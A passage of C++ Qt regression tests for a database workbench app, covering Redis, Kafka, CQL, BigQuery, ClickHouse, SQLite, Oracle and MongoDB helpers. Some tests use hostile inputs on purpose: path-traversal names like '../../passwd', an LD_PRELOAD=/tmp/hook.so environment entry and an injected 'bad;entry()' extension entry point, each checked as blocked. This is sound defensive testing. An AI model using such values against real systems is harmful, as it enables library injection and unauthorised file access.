        QCOMPARE(res.matches.at(1).offset, 11);
    }

    // AZ3: Redis inline TTL human labels & persistent/expiring filters
    {
        QCOMPARE(quesail::formatRedisTtlLabel(-1), QStringLiteral("永不过期"));
        QCOMPARE(quesail::formatRedisTtlLabel(-2), QStringLiteral("不存在"));
        QCOMPARE(quesail::formatRedisTtlLabel(45), QStringLiteral("45s"));
        QCOMPARE(quesail::formatRedisTtlLabel(3665), QStringLiteral("1h 1m"));
        QCOMPARE(quesail::formatRedisTtlLabel(90000), QStringLiteral("1d 1h"));

        const QVector<quesail::RedisKeyRowSummary> rows{
            {QStringLiteral("session:1"), QStringLiteral("string"), 120, QStringLiteral("ok")},
            {QStringLiteral("config:global"), QStringLiteral("hash"), -1, QStringLiteral("4 fields")},
            {QStringLiteral("temp:cache"), QStringLiteral("string"), 7200, QStringLiteral("x")},
        };
        const auto persistent = quesail::filterRedisKeyRows(
            rows, {}, quesail::RedisTtlFilter::PersistentOnly);
        QCOMPARE(persistent.size(), 1);
        QCOMPARE(persistent.at(0).key, QStringLiteral("config:global"));

        const auto soon = quesail::filterRedisKeyRows(
            rows, {}, quesail::RedisTtlFilter::ExpiringWithinSeconds, 300);
        QCOMPARE(soon.size(), 1);
        QCOMPARE(soon.at(0).key, QStringLiteral("session:1"));
    }

    // AZ4: Preserve query tabs when disconnecting connection
    {
        const QVector<quesail::ui::WorkspaceTabCloseEntry> tabs{
            {0, QStringLiteral("p1"), true, false},
            {1, QStringLiteral("p1"), false, false},
            {2, QStringLiteral("p2"), true, false},
        };
        const auto plan = quesail::ui::planTabsOnConnectionClose(tabs, QStringLiteral("p1"), true);
        QCOMPARE(plan.size(), 3);
        QCOMPARE(plan.at(0).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
        QCOMPARE(plan.at(1).action, quesail::ui::TabDisconnectAction::CloseTransient);
        QCOMPARE(plan.at(2).action, quesail::ui::TabDisconnectAction::KeepUntouched);
    }

    // AZ5: Per-OS-user bastion-host single-instance lock key isolation
    {
        const QString aliceA = computePerUserInstanceLockKey(QStringLiteral("Alice"), QStringLiteral("/home/alice/.quesail"));
        const QString aliceB = computePerUserInstanceLockKey(QStringLiteral("alice"), QStringLiteral("/home/alice/.quesail/"));
        const QString bob = computePerUserInstanceLockKey(QStringLiteral("bob"), QStringLiteral("/home/bob/.quesail"));
        QCOMPARE(aliceA, aliceB);
        QVERIFY(aliceA != bob);
        QVERIFY(aliceA.startsWith(QStringLiteral("quesail-user-alice-")));
    }

    // AZ6: Per-database saved SQL query directories & scoped search
    {
        const QString dirPath = quesail::buildDatabaseQueryDirectoryPath(
            QStringLiteral("/Users/demo/Queries"), QStringLiteral("prod-pg"), QStringLiteral("billing"));
        QCOMPARE(dirPath, QStringLiteral("/Users/demo/Queries/prod-pg/billing"));

        const QVector<quesail::ScopedQueryFileEntry> entries{
            {QStringLiteral("/Users/demo/Queries/prod-pg/billing/monthly_close.sql"),
             QStringLiteral("prod-pg"), QStringLiteral("billing"), {QStringLiteral("finance")}},
            {QStringLiteral("/Users/demo/Queries/prod-pg/users/audit.sql"),
             QStringLiteral("prod-pg"), QStringLiteral("users"), {QStringLiteral("finance")}},
        };
        const auto hits = quesail::searchScopedQueryFiles(
            entries, QStringLiteral("prod-pg"), QStringLiteral("billing"), QStringLiteral("finance"));
        QCOMPARE(hits.size(), 1);
        QCOMPARE(hits.at(0).database, QStringLiteral("billing"));
    }
}

void WorkbenchRegressionTest::testSprintAZBugFixesAndRegressions() {
    // Regression AZ1: Invalid DB name or non-PG URL fails safely
    {
        QString err;
        QVERIFY(quesail::rewritePostgresUrlDatabase(
                    QStringLiteral("postgresql://host:5432/db"), QStringLiteral("bad/db"), &err)
                    .isEmpty());
        QVERIFY(!err.isEmpty());
        QVERIFY(quesail::rewritePostgresUrlDatabase(
                    QStringLiteral("mysql://host:3306/db"), QStringLiteral("other"), &err)
                    .isEmpty());
    }

    // Regression AZ2: searchKey=false ignores key-only matches
    {
        const QVector<quesail::KafkaMessageRecord> msgs{
            {0, 1, 1000, QStringLiteral("needle-key"), QStringLiteral("unrelated-body")},
        };
        quesail::KafkaMessageFilterOptions opts;
        opts.query = QStringLiteral("needle");
        opts.searchKey = false;
        opts.searchValue = true;
        QVERIFY(quesail::filterKafkaMessages(msgs, opts).matches.isEmpty());
    }

    // Regression AZ4: Unsaved edits ALWAYS trigger DetachPreserveDraft even with preserveQueryTabs=false
    {
        const QVector<quesail::ui::WorkspaceTabCloseEntry> tabs{
            {0, QStringLiteral("p1"), false, true},
            {1, QStringLiteral("p1"), true, true},
        };
        const auto plan = quesail::ui::planTabsOnConnectionClose(tabs, QStringLiteral("p1"), false);
        QCOMPARE(plan.at(0).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
        QCOMPARE(plan.at(1).action, quesail::ui::TabDisconnectAction::DetachPreserveDraft);
    }

    // Regression AZ5 & AZ6: Unsafe username bounded & path traversal neutralized
    {
        const QString longUser(QStringLiteral("u/ser name;") + QString(50, QLatin1Char('a')));
        const QString lockKey = computePerUserInstanceLockKey(longUser, QStringLiteral("/tmp/d"));
        QVERIFY(lockKey.size() <= 64);
        QVERIFY(!lockKey.contains(QLatin1Char('/')));
        QVERIFY(!lockKey.contains(QLatin1Char(';')));

        const QString safeDir = quesail::buildDatabaseQueryDirectoryPath(
            QStringLiteral("/base/queries"), QStringLiteral("../etc"), QStringLiteral("../../passwd"));
        QVERIFY(safeDir.startsWith(QStringLiteral("/base/queries/")));
        QVERIFY(!safeDir.contains(QStringLiteral("..")));
    }
}

void WorkbenchRegressionTest::testSprintBAFeatures() {
    // BA1: Dynamic SQL execution plan (\gexec)
    {
        const QVector<QStringList> rows{
            {QStringLiteral("1"), QStringLiteral("ANALYZE public.orders;")},
            {QStringLiteral("2"), QStringLiteral("   ")},
            {QStringLiteral("3"), QStringLiteral("-- cleanup\nDROP TABLE temp_old;")},
            {QStringLiteral("4")},
        };
        const auto plan = quesail::buildDynamicSqlExecutionPlan(
            quesail::DatabaseKind::PostgreSQL, rows, 1, 50, 1024 * 1024);
        QVERIFY(plan.valid);
        QCOMPARE(plan.statements.size(), 2);
        QCOMPARE(plan.skippedEmptyCells, 2);
        QVERIFY(!plan.truncated);
        QVERIFY(plan.hasDestructiveOrDdl);
        QVERIFY(!plan.warning.isEmpty());
    }

    // BA2: Cassandra CQL consistency level parsing, formatting & write validation
    {
        const auto lvl = quesail::parseCqlConsistencyLevel(QStringLiteral("local quorum"));
        QVERIFY(lvl.has_value());
        QCOMPARE(*lvl, quesail::CqlConsistencyLevel::LocalQuorum);
        QCOMPARE(quesail::formatCqlConsistencyLevel(*lvl), QStringLiteral("LOCAL_QUORUM"));
        QString reason;
        QVERIFY(quesail::isValidCqlWriteConsistency(*lvl, &reason));
        QVERIFY(reason.isEmpty());
        QCOMPARE(quesail::buildCqlConsistencyCommand(*lvl), QStringLiteral("CONSISTENCY LOCAL_QUORUM;"));

        const auto serial = quesail::parseCqlConsistencyLevel(QStringLiteral("SERIAL"));
        QVERIFY(serial.has_value());
        QVERIFY(!quesail::isValidCqlWriteConsistency(*serial, &reason));
        QVERIFY(!reason.isEmpty());
    }

    // BA3: ApplicationSettings persistence, bundle roundtrip & SqlEditor cursor advance
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString cfgPath = dir.filePath(QStringLiteral("settings.json"));

        ApplicationSettings s;
        s.themeMode = QStringLiteral("dark");
        s.advanceCursorOnLineComment = true;
        s.showResultTabTooltips = false;
        s.objectNavigation.showColumnNullability = true;
        s.objectNavigation.sortObjectsAlphabetically = true;
        s.objectNavigation.sortColumnsAlphabetically = false;
        s.objectNavigation.sortCaseInsensitive = false;
        saveApplicationSettings(cfgPath, s);

        const ApplicationSettings loaded = loadApplicationSettings(cfgPath);
        QVERIFY(loaded.advanceCursorOnLineComment);
        QVERIFY(!loaded.showResultTabTooltips);
        QVERIFY(loaded.objectNavigation.showColumnNullability);
        QVERIFY(loaded.objectNavigation.sortObjectsAlphabetically);
        QVERIFY(!loaded.objectNavigation.sortColumnsAlphabetically);
        QVERIFY(!loaded.objectNavigation.sortCaseInsensitive);

        const QByteArray bundle = exportSanitizedSettingsBundle(loaded);
        ApplicationSettings imported;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, imported, &err));
        QCOMPARE(imported.themeMode, QStringLiteral("dark"));
        QVERIFY(imported.advanceCursorOnLineComment);
        QVERIFY(!imported.showResultTabTooltips);

        QCOMPARE(quesail::ui::formatResultTabTooltip(QStringLiteral("SELECT * FROM t"), false), QString());
        QCOMPARE(quesail::ui::formatResultTabTooltip(QStringLiteral("SELECT  1\nFROM  t"), true, 32),
                 QStringLiteral("SELECT 1 FROM t"));
        QCOMPARE(quesail::ui::formatResultTabTooltip(QString(30, QLatin1Char('x')), true, 16),
                 QString(16, QLatin1Char('x')) + QStringLiteral("..."));

        SqlEditor ed;
        ed.setPlainText(QStringLiteral("SELECT 1;\nSELECT 2;\nSELECT 3;"));
        auto cursor = ed.textCursor();
        cursor.setPosition(3); // line 0, col 3
        ed.setTextCursor(cursor);
        ed.setAdvanceCursorOnLineComment(true);
        ed.toggleLineComment();
        QVERIFY(ed.toPlainText().startsWith(QStringLiteral("-- SELECT 1;")));
        QCOMPARE(ed.textCursor().blockNumber(), 1);
    }

    // BA4: BigQuery scheduled jobs & dataset routines INFORMATION_SCHEMA queries
    {
        quesail::BigQuerySavedQueryInspectOptions opts;
        opts.projectId = QStringLiteral("analytics-prod");
        opts.region = QStringLiteral("us");
        opts.dataset = QStringLiteral("billing_ds");
        opts.scheduledOnly = true;
        opts.lookbackDays = 14;
        opts.limit = 50;
        const QString jobsSql = quesail::buildBigQueryScheduledJobsSql(opts);
        QVERIFY(jobsSql.contains(QStringLiteral("`analytics-prod`.`region-us`.INFORMATION_SCHEMA.JOBS_BY_PROJECT")));
        QVERIFY(jobsSql.contains(QStringLiteral("scheduled_query_%")));
        QVERIFY(jobsSql.contains(QStringLiteral("destination_table.dataset_id = 'billing_ds'")));
        QVERIFY(jobsSql.contains(QStringLiteral("LIMIT 50;")));

        const QString routinesSql = quesail::buildBigQueryDatasetRoutinesSql(
            QStringLiteral("analytics-prod"), QStringLiteral("billing_ds"));
        QVERIFY(routinesSql.contains(QStringLiteral("`analytics-prod`.`billing_ds`.INFORMATION_SCHEMA.ROUTINES")));
    }

    // BA5: Consistent schema & connection resolution for opened .sql scripts
    {
        const QVector<quesail::ScriptFolderBinding> bindings{
            {QStringLiteral("/repo/sql/pg"), QStringLiteral("p_pg"), QStringLiteral("app_db"), QString{}},
        };
        const quesail::ScriptContextTarget active{
            QStringLiteral("p_pg"), QStringLiteral("app_db"), QStringLiteral("analytics")};
        const auto resolved = quesail::resolveOpenedScriptContext(
            QStringLiteral("/repo/sql/pg/report.sql"),
            bindings,
            active,
            {QStringLiteral("p_pg"), QStringLiteral("p_mysql")});
        QCOMPARE(resolved.source, quesail::ScriptContextSource::FolderBinding);
        QCOMPARE(resolved.target.profileId, QStringLiteral("p_pg"));
        QCOMPARE(resolved.target.database, QStringLiteral("app_db"));
        QCOMPARE(resolved.target.schema, QStringLiteral("analytics"));
        QVERIFY(resolved.preservedActiveSchema);

        const auto fallback = quesail::resolveOpenedScriptContext(
            QStringLiteral("/other/ad_hoc.sql"),
            bindings,
            active,
            {QStringLiteral("p_pg"), QStringLiteral("p_mysql")});
        QCOMPARE(fallback.source, quesail::ScriptContextSource::ActiveContext);
        QCOMPARE(fallback.target.schema, QStringLiteral("analytics"));
    }

    // BA6: MongoDB SSH tunnel URI rewrite & directConnection
    {
        const auto res = quesail::rewriteMongoUriForSshTunnel(
            QStringLiteral("mongodb+srv://alice:s3cr3t@cluster0.internal.net/orders?replicaSet=rs0&authSource=admin&tls=true"),
            QStringLiteral("127.0.0.1"), 27018, true);
        QVERIFY(res.valid);
        QVERIFY(res.forcedDirectConnection);
        QVERIFY(res.rewrittenUri.startsWith(QStringLiteral("mongodb://alice@127.0.0.1:27018/orders?")));
        QVERIFY(!res.rewrittenUri.contains(QStringLiteral("s3cr3t")));
        QVERIFY(!res.rewrittenUri.contains(QStringLiteral("replicaSet=")));
        QVERIFY(res.rewrittenUri.contains(QStringLiteral("directConnection=true")));
        QVERIFY(res.rewrittenUri.contains(QStringLiteral("authSource=admin")));
    }

    // BA7: Reserved keyword column name matching in editable result grid
    {
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("`t`.`level`")), QStringLiteral("level"));
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("[dbo].[order]")), QStringLiteral("order"));
        QCOMPARE(quesail::normalizeEditableColumnLookupName(QStringLiteral("\"schema\".\"GROUP\"")), QStringLiteral("GROUP"));

        quesail::TableDefinition schema;
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        quesail::TableColumn c2;
        c2.name = QStringLiteral("level");
        quesail::TableColumn c3;
        c3.name = QStringLiteral("Order");
        schema.columns = {c1, c2, c3};

        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("`level`"), quesail::DatabaseKind::MySQL), 1);
        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("\"t\".\"order\""), quesail::DatabaseKind::PostgreSQL), 2);
        QCOMPARE(quesail::resolveEditableTableColumnIndex(schema, QStringLiteral("missing_col")), -1);
    }

    // BA9: Navigator column nullability label & separate object/column sorting
    {
        quesail::NavigatorColumnLabelOptions opts;
        opts.showType = true;
        opts.showNullability = true;
        opts.showComment = true;
        QCOMPARE(quesail::formatNavigatorColumnLabel(QStringLiteral("status"), QStringLiteral("varchar(32)"), false, QStringLiteral("状态"), opts),
                 QStringLiteral("status (varchar(32), NOT NULL, 状态)"));
        QCOMPARE(quesail::formatNavigatorColumnLabel(QStringLiteral("note"), QStringLiteral("text"), true, QString{}, opts),
                 QStringLiteral("note (text, NULL)"));

        quesail::NavigatorSortPolicy sortPolicy;
        sortPolicy.sortObjectsAlphabetically = true;
        sortPolicy.sortColumnsAlphabetically = false;
        sortPolicy.caseInsensitive = true;

        const QStringList objects{QStringLiteral("zeta"), QStringLiteral("Alpha"), QStringLiteral("beta")};
        QCOMPARE(quesail::sortNavigatorEntries(objects, false, sortPolicy),
                 (QStringList{QStringLiteral("Alpha"), QStringLiteral("beta"), QStringLiteral("zeta")}));

        const QStringList cols{QStringLiteral("id"), QStringLiteral("user_id"), QStringLiteral("amount")};
        QCOMPARE(quesail::sortNavigatorEntries(cols, true, sortPolicy), cols);
    }

    // BA10-BA12: SQLite load_extension SQL, SQL file tab launch decision, schema-qualified COMMENT DDL
    {
        QString err;
        const QString loadSql = quesail::buildSqliteLoadExtensionSql(
            {QStringLiteral("/opt/fts/lib's_tok.so"), QStringLiteral("sqlite3_custom_fts_init")}, &err);
        QCOMPARE(loadSql, QStringLiteral("SELECT load_extension('/opt/fts/lib''s_tok.so', 'sqlite3_custom_fts_init');"));

        const auto tabDecision = quesail::decideSqlFileExecutionTarget(true, 128 * 1024, 1);
        QCOMPARE(tabDecision.target, quesail::SqlFileExecutionTarget::NewQueryTab);
        QVERIFY(tabDecision.openInNewTabAllowed);

        const QStringList ddl = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::Oracle,
            QStringLiteral("hr"),
            QStringLiteral("employees"),
            QStringLiteral("员工主表"),
            {{QStringLiteral("emp_no"), QStringLiteral("工号 '主键'")}},
            true);
        QCOMPARE(ddl.size(), 2);
        QVERIFY(ddl.at(0).contains(QStringLiteral("COMMENT ON TABLE \"hr\".\"employees\" IS '员工主表';")));
        QVERIFY(ddl.at(1).contains(QStringLiteral("COMMENT ON COLUMN \"hr\".\"employees\".\"emp_no\" IS '工号 ''主键''';")));
    }
}

void WorkbenchRegressionTest::testSprintBABugFixesAndRegressions() {
    // Regression BA1: Truncation & negative column index safety for \gexec
    {
        QVERIFY(!quesail::buildDynamicSqlExecutionPlan(quesail::DatabaseKind::PostgreSQL, {{QStringLiteral("SELECT 1")}}, -1).valid);
        const QVector<QStringList> rows{{QStringLiteral("SELECT 1")}, {QStringLiteral("SELECT 2")}, {QStringLiteral("SELECT 3")}};
        const auto capped = quesail::buildDynamicSqlExecutionPlan(quesail::DatabaseKind::PostgreSQL, rows, 0, 2);
        QVERIFY(capped.valid);
        QCOMPARE(capped.statements.size(), 2);
        QVERIFY(capped.truncated);
    }

    // Regression BA2/BA4/BA6: Invalid CQL consistency, BigQuery project validation, Mongo tunnel validation
    {
        QVERIFY(!quesail::parseCqlConsistencyLevel(QStringLiteral("INVALID_QUORUM")).has_value());
        quesail::BigQuerySavedQueryInspectOptions badBq;
        badBq.projectId = QStringLiteral("INVALID PROJECT!");
        QVERIFY(quesail::buildBigQueryScheduledJobsSql(badBq).isEmpty());
        QVERIFY(!quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mysql://host/db"), QStringLiteral("127.0.0.1"), 27017).valid);
        QVERIFY(!quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mongodb://h/db"), QStringLiteral("127.0.0.1"), 0).valid);
        const auto ipv6 = quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mongodb://h/db"), QStringLiteral("::1"), 27019, false);
        QVERIFY(ipv6.valid);
        QVERIFY(ipv6.rewrittenUri.startsWith(QStringLiteral("mongodb://[::1]:27019/db")));
    }

    // Regression BA8: Stale / timed-out connection recovery diagnosis vs regular SQL syntax error
    {
        const auto mysqlGone = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::MySQL, QStringLiteral("2006"), QStringLiteral("MySQL server has gone away"));
        QVERIFY(mysqlGone.isStaleConnection);
        QVERIFY(mysqlGone.shouldInvalidateMetadata);
        QCOMPARE(mysqlGone.category, QStringLiteral("server_gone"));

        const auto pgAdminStop = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("57P01"), QStringLiteral("terminating connection due to administrator command"));
        QVERIFY(pgAdminStop.isStaleConnection);
        QVERIFY(pgAdminStop.shouldInvalidateMetadata);

        const auto sshLost = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QString{}, QStringLiteral("SSH tunnel channel closed: EOF while reading"));
        QVERIFY(sshLost.isStaleConnection);
        QCOMPARE(sshLost.category, QStringLiteral("tunnel_closed"));

        const auto syntaxErr = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("42601"), QStringLiteral("syntax error at or near \"FROM\""));
        QVERIFY(!syntaxErr.isStaleConnection);
        QVERIFY(!syntaxErr.shouldInvalidateMetadata);
    }

    // Regression BA10-BA12: SQLite path/entry rejection, oversized SQL file forced background, GBase8c/GBase8a comment DDL
    {
        QString err;
        QVERIFY(quesail::buildSqliteLoadExtensionSql({QStringLiteral("../evil.so"), QString{}}, &err).isEmpty());
        QVERIFY(quesail::buildSqliteLoadExtensionSql({QStringLiteral("/ok/fts.dll"), QStringLiteral("bad;entry()")}, &err).isEmpty());

        const auto bigFileDecision = quesail::decideSqlFileExecutionTarget(true, 16LL * 1024 * 1024, 1, 4LL * 1024 * 1024);
        QCOMPARE(bigFileDecision.target, quesail::SqlFileExecutionTarget::BackgroundTask);
        QVERIFY(!bigFileDecision.openInNewTabAllowed);

        const QStringList gbase8c = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::GBase8c, QStringLiteral("fin"), QStringLiteral("ledger"), QStringLiteral("总账"),
            {{QStringLiteral("amt"), QStringLiteral("金额")}}, true);
        QCOMPARE(gbase8c.size(), 2);
        QVERIFY(gbase8c.at(1).contains(QStringLiteral("COMMENT ON COLUMN")));

        const QStringList gbase8a = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::GBase8a, QStringLiteral("fin"), QStringLiteral("ledger"), QStringLiteral("总账"),
            {{QStringLiteral("amt"), QStringLiteral("金额")}}, true);
        QCOMPARE(gbase8a.size(), 1);
        QVERIFY(gbase8a.at(0).contains(QStringLiteral("ALTER TABLE")));
    }
}

void WorkbenchRegressionTest::testSprintBBFeatures() {
    // BB1: Binary hex paste parser, dialect SQL literal formatter & Oracle RAW display
    {
        const auto parsed = quesail::parsePastedBinaryHex(QStringLiteral("0xdead-beef 01"));
        QVERIFY(parsed.has_value());
        QCOMPARE(*parsed, QByteArray::fromHex("deadbeef01"));

        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::Oracle),
                 QStringLiteral("HEXTORAW('CAFE01')"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("E'\\\\xcafe01'"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'CAFE01'"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0xCAFE01"));

        const QByteArray raw16 = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        QCOMPARE(quesail::formatOracleRawDisplay(raw16, false),
                 QStringLiteral("00112233445566778899AABBCCDDEEFF"));
        QCOMPARE(quesail::formatOracleRawDisplay(raw16, true),
                 QStringLiteral("00112233-4455-6677-8899-AABBCCDDEEFF"));
    }

    // BB2: Base64 / data URI image decoder
    {
        // Minimal valid 1x1 PNG bytes
        const QByteArray pngHeader = QByteArray::fromHex("89504E470D0A1A0A0000000D49484452");
        const QString uriCell = QStringLiteral("data:image/png;base64,") + QString::fromLatin1(pngHeader.toBase64());
        const auto decoded = quesail::decodeBase64ImageCell(uriCell);
        QVERIFY(decoded.valid);
        QVERIFY(decoded.hadDataUriPrefix);
        QCOMPARE(decoded.mimeType, QStringLiteral("image/png"));
        QCOMPARE(decoded.imageBytes, pngHeader);

        const QByteArray svg("<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>");
        const auto svgDecoded = quesail::decodeBase64ImageCell(QString::fromLatin1(svg.toBase64()));
        QVERIFY(svgDecoded.valid);
        QVERIFY(!svgDecoded.hadDataUriPrefix);
        QCOMPARE(svgDecoded.mimeType, QStringLiteral("image/svg+xml"));
    }

    // BB3: SQLite ATTACH / DETACH DATABASE & PRAGMA database_list parsing
    {
        QString err;
        const QString attach = quesail::buildSqliteAttachDatabaseSql(
            QStringLiteral("/data/archive'2026.db"), QStringLiteral("archive_db"), &err);
        QCOMPARE(attach, QStringLiteral("ATTACH DATABASE '/data/archive''2026.db' AS \"archive_db\";"));
        const QString detach = quesail::buildSqliteDetachDatabaseSql(QStringLiteral("archive_db"), &err);
        QCOMPARE(detach, QStringLiteral("DETACH DATABASE \"archive_db\";"));

        const auto list = quesail::parseSqliteDatabaseListRows({
            {QStringLiteral("0"), QStringLiteral("main"), QStringLiteral("/data/app.db")},
            {QStringLiteral("2"), QStringLiteral("archive_db"), QStringLiteral("/data/archive.db")},
        });
        QCOMPARE(list.size(), 2);
        QVERIFY(list.at(0).isMainOrTemp);
        QVERIFY(!list.at(1).isMainOrTemp);
        QCOMPARE(list.at(1).alias, QStringLiteral("archive_db"));
    }

    // BB4: ClickHouse dictionaries SQL + HTTP proxy error unwrapping
    {
        const QString catSql = quesail::buildClickHouseDictionariesCatalogSql(QStringLiteral("analytics"));
        QVERIFY(catSql.contains(QStringLiteral("system.dictionaries")));
        QVERIFY(catSql.contains(QStringLiteral("WHERE database = 'analytics'")));

        QCOMPARE(quesail::buildClickHouseShowCreateDictionarySql(QStringLiteral("analytics"), QStringLiteral("geo_ip")),
                 QStringLiteral("SHOW CREATE DICTIONARY `analytics`.`geo_ip`;"));
        QCOMPARE(quesail::buildClickHouseReloadDictionarySql(QStringLiteral("analytics"), QStringLiteral("geo_ip")),
                 QStringLiteral("SYSTEM RELOAD DICTIONARY `analytics`.`geo_ip`;"));

        const QString unwrapped = quesail::extractClickHouseHttpErrorMessage(
            500,
            QStringLiteral("<html><body>Code: 60. DB::Exception: Table default.missing does not exist. Stack trace: 0x1</body></html>"),
            QStringLiteral("60"));
        QVERIFY(unwrapped.contains(QStringLiteral("DB::Exception: Table default.missing does not exist")));
        QVERIFY(!unwrapped.contains(QStringLiteral("<html>")));
        QVERIFY(!unwrapped.contains(QStringLiteral("Stack trace:")));
    }

    // BB5: Oracle package call target resolution
    {
        const auto twoPart = quesail::resolveOraclePackageCallTarget(
            QStringLiteral("pkg_billing.calc_tax(100, 'USD')"), QStringLiteral("HR"));
        QVERIFY(twoPart.valid);
        QCOMPARE(twoPart.schema, QStringLiteral("HR"));
        QCOMPARE(twoPart.packageName, QStringLiteral("pkg_billing"));
        QCOMPARE(twoPart.memberName, QStringLiteral("calc_tax"));

        const auto threePart = quesail::resolveOraclePackageCallTarget(
            QStringLiteral("\"FIN\".\"PKG_LEDGER\".\"POST_ENTRY\""), QStringLiteral("HR"));
        QVERIFY(threePart.valid);
        QCOMPARE(threePart.schema, QStringLiteral("FIN"));
        QCOMPARE(threePart.packageName, QStringLiteral("PKG_LEDGER"));
        QCOMPARE(threePart.memberName, QStringLiteral("POST_ENTRY"));
    }

    // BB6: Oracle NLS mapping & safe connection env vars
    {
        const auto tw = quesail::mapUiLocaleToOracleNls(QStringLiteral("zh-TW"));
        QCOMPARE(tw.nlsLanguage, QStringLiteral("TRADITIONAL CHINESE"));
        QCOMPARE(tw.nlsTerritory, QStringLiteral("TAIWAN"));
        QCOMPARE(tw.nlsLangEnv, QStringLiteral("TRADITIONAL CHINESE_TAIWAN.AL32UTF8"));

        const auto env = quesail::parseConnectionEnvVars(QStringLiteral(
            "# comment\nTZ=UTC\nNLS_DATE_FORMAT=\"YYYY-MM-DD\"\nLD_PRELOAD=/tmp/hook.so\nPATH=/evil\n"));
        QCOMPARE(env.entries.size(), 2);
        QCOMPARE(env.entries.at(0), qMakePair(QStringLiteral("TZ"), QStringLiteral("UTC")));
        QCOMPARE(env.entries.at(1), qMakePair(QStringLiteral("NLS_DATE_FORMAT"), QStringLiteral("YYYY-MM-DD")));
        QCOMPARE(env.blockedKeys, (QStringList{QStringLiteral("LD_PRELOAD"), QStringLiteral("PATH")}));
    }

    // BB7: Auto-generated / identity column filtering on INSERT
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn cId;
        cId.name = QStringLiteral("id");
        cId.autoIncrement = true;
        cId.generation = QStringLiteral("GENERATED ALWAYS AS IDENTITY");
        quesail::TableColumn cName;
        cName.name = QStringLiteral("name");
        quesail::TableColumn cFull;
        cFull.name = QStringLiteral("full_label");
        cFull.generatedExpression = QStringLiteral("CONCAT(name, '')");
        tbl.columns = {cId, cName, cFull};

        const auto sel = quesail::selectInsertableColumns(
            quesail::DatabaseKind::SapHana, tbl, {999, QStringLiteral("Alice"), QStringLiteral("ignored")});
        QCOMPARE(sel.includedColumnIndices, QVector<int>({1}));
        QCOMPARE(sel.omittedAutoColumns, (QStringList{QStringLiteral("id"), QStringLiteral("full_label")}));
    }

    // BB8 & BB9: Vim motion / replace mode & editor vertical indent guide columns
    {
        const auto rWait = quesail::applyVimNormalKey(QStringLiteral("abc"), 1, quesail::VimMode::Normal, QStringLiteral("r"));
        QVERIFY(rWait.handled);
        QCOMPARE(rWait.nextMode, quesail::VimMode::PendingReplace);

        const auto replaced = quesail::applyVimNormalKey(rWait.newText, rWait.newCursorPos, rWait.nextMode, QStringLiteral("Z"));
        QVERIFY(replaced.handled);
        QCOMPARE(replaced.nextMode, quesail::VimMode::Normal);
        QCOMPARE(replaced.newText, QStringLiteral("aZc"));
        QCOMPARE(replaced.newCursorPos, 1);

        const auto guides = computeIndentGuideColumns(QStringLiteral("SELECT *\n    FROM (\n\n        SELECT 1\n    )"), 4);
        QCOMPARE(guides.size(), 5);
        QVERIFY(guides.at(0).isEmpty());
        QCOMPARE(guides.at(1), QVector<int>({4}));
        QCOMPARE(guides.at(2), QVector<int>({4})); // blank line bridges min(4, 8)
        QCOMPARE(guides.at(3), QVector<int>({4, 8}));
        QCOMPARE(guides.at(4), QVector<int>({4}));
    }

    // BB10: XML column read projection & bounded XML pretty preview
    {
        QCOMPARE(quesail::buildXmlColumnReadProjection(quesail::DatabaseKind::SQLServer, QStringLiteral("payload"), QStringLiteral("xml")),
                 QStringLiteral("CAST([payload] AS NVARCHAR(MAX)) AS [payload]"));
        QCOMPARE(quesail::buildXmlColumnReadProjection(quesail::DatabaseKind::Oracle, QStringLiteral("DOC"), QStringLiteral("SYS.XMLTYPE")),
                 QStringLiteral("CASE WHEN \"DOC\" IS NULL THEN NULL ELSE (\"DOC\").getClobVal() END AS \"DOC\""));

        bool trunc = false;
        const QString pretty = quesail::formatBoundedXmlPreview(QStringLiteral("<root><item id=\"1\">ok</item></root>"), 4096, &trunc);
        QVERIFY(!trunc);
        QVERIFY(pretty.contains(QStringLiteral("\n  <item id=\"1\">ok</item>")));
    }

    // BB11-BB15: Updater policy, NVARCHAR half-length, subtree preservation, UUID v7, presets & terminal sync
    {
        quesail::UpdateReminderPolicy pol{QStringLiteral("0.60.0"), 2000, true};
        QVERIFY(!quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.1"), pol, 1500)); // snoozed
        QVERIFY(!quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.0"), pol, 2500)); // skipped
        QVERIFY(quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.1"), pol, 2500));
        QCOMPARE(quesail::computeUpdateSnoozeDeadlineMs(1000, 7), 1000LL + 7LL * 86400LL * 1000LL);

        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("nvarchar"), 200), 100);
        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("varchar"), 200), 200);
